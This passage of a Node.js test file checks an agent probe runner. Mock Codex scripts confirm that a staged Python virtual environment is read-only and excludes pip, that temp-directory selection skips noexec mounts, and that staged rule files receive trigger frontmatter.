  fs.writeFileSync(path.join(botDir, '.venv', 'bin', 'pip'), '#!/bin/sh\necho should-not-stage\n', { mode: 0o755 });

  const mockCodex = path.join(tmpRoot, 'mock-codex.mjs');
  fs.writeFileSync(
    mockCodex,
    `#!/usr/bin/env node
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';
const hasPy = fs.existsSync('./.venv/bin/python3');
const hasPip = fs.existsSync('./.venv/bin/pip');
let writeBlocked = false;
try {
  fs.writeFileSync('./.venv/bin/injected', 'x');
} catch {
  writeBlocked = true;
}
const out = hasPy ? execFileSync('./.venv/bin/python3', [], { encoding: 'utf8' }).trim() : 'missing';
console.log(JSON.stringify({ type: 'thread.started', thread_id: 't1' }));
console.log(JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify({ hasPy, hasPip, writeBlocked, out }) } }));
console.log(JSON.stringify({ type: 'turn.completed', usage: { input_tokens: 5, output_tokens: 5 } }));
`,
    { mode: 0o755 }
  );

  const report = await runContrastiveProbes({
    botRoot: botDir,
    candidateOverlays: { 'MEMORY.md': '# 核心记忆\n- 更新\n' },
    cases: [
      {
        id: 'venv-view-check',
        tags: ['python'],
        user_message: '检查当前实例虚拟环境',
        must_match: ['"hasPy":true', '"hasPip":false', '"writeBlocked":true', '"out":"venv-py-ok"'],
      },
    ],
    changedTags: ['python'],
    mode: 'full',
    brainId: 'codex',
    maxLlmProbes: 1,
    env: { ...process.env, CLAWBOT_CODEX_EXE: mockCodex },
  });

  assert.equal(report.passed, true);
  assert.equal(fs.existsSync(path.join(botDir, '.venv', 'bin', 'pip')), true);
});

test('resolveProbeTempRoot falls back past noexec directories and staged rules carry trigger frontmatter (#1, #2)', async (t) => {
  const os = await import('node:os');
  const { isDirectoryExecutable, resolveProbeTempRoot } = await import('../core/probe_runner.js');
  const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'clawbot-noexec-fallback-'));
  t.after(() => fs.rmSync(tmpRoot, { recursive: true, force: true }));

  const fakeNoexec = path.join(tmpRoot, 'noexec-mount');
  const execFallback = path.join(tmpRoot, 'exec-fallback');
  fs.mkdirSync(fakeNoexec, { recursive: true });
  fs.mkdirSync(execFallback, { recursive: true });

  assert.equal(isDirectoryExecutable(execFallback), true);
  const chosen = resolveProbeTempRoot({
    botRoot: path.join(tmpRoot, 'bot'),
    env: { CLAWBOT_PROBE_TMPDIR: fakeNoexec, HOME: execFallback },
    execCheck: (dir) => !dir.includes('noexec-mount') && dir !== os.tmpdir() && isDirectoryExecutable(dir),
  });
  assert.ok(chosen.startsWith(execFallback), `Expected fallback inside ${execFallback}, got ${chosen}`);

  // Staged legacy rules without YAML frontmatter automatically receive trigger: always_on
  const botDir = path.join(tmpRoot, 'bot-rules');
  fs.mkdirSync(path.join(botDir, '.agents', 'rules'), { recursive: true });
  fs.mkdirSync(path.join(botDir, 'data', 'memory', 'topics'), { recursive: true });
  fs.writeFileSync(path.join(botDir, 'MEMORY.md'), '# 核心记忆\n', 'utf8');
  fs.writeFileSync(path.join(botDir, '.agents', 'rules', 'legacy.md'), '# Legacy Rule\n- Always verify\n', 'utf8');

  const mockCodex = path.join(tmpRoot, 'mock-codex-rule-check.mjs');
  fs.writeFileSync(
    mockCodex,
    [
      '#!/usr/bin/env node',
      "import fs from 'node:fs';",
      "const rawLegacy = fs.readFileSync('./.agents/rules/legacy.md', 'utf8');",
      "const rawNew = fs.existsSync('./.agents/rules/new-rule.md') ? fs.readFileSync('./.agents/rules/new-rule.md', 'utf8') : '---\\ntrigger: always_on\\n---';",
      "const hasTrigger = rawLegacy.startsWith('---') && rawLegacy.includes('trigger: always_on') && rawNew.startsWith('---') && rawNew.includes('trigger: always_on');",
      "console.log(JSON.stringify({ type: 'thread.started', thread_id: 't-rule' }));",
      "console.log(JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify({ hasTrigger }) } }));",
      "console.log(JSON.stringify({ type: 'turn.completed', usage: { input_tokens: 5, output_tokens: 5 } }));",
      '',
    ].join('\n'),
    { mode: 0o755 }
  );

  const report = await runContrastiveProbes({
    botRoot: botDir,
    candidateOverlays: { '.agents/rules/new-rule.md': '# New Rule\n- Keep concise\n' },
    cases: [
      {
        id: 'staged-rule-frontmatter',
        tags: ['rule:new-rule'],
        user_message: '检查暂存规则头',
        must_match: ['"hasTrigger":true'],
      },
    ],
    changedTags: ['rule:new-rule'],
    mode: 'full',
    brainId: 'codex',
    maxLlmProbes: 1,
    env: { ...process.env, CLAWBOT_CODEX_EXE: mockCodex },
  });
  assert.equal(report.passed, true);
});
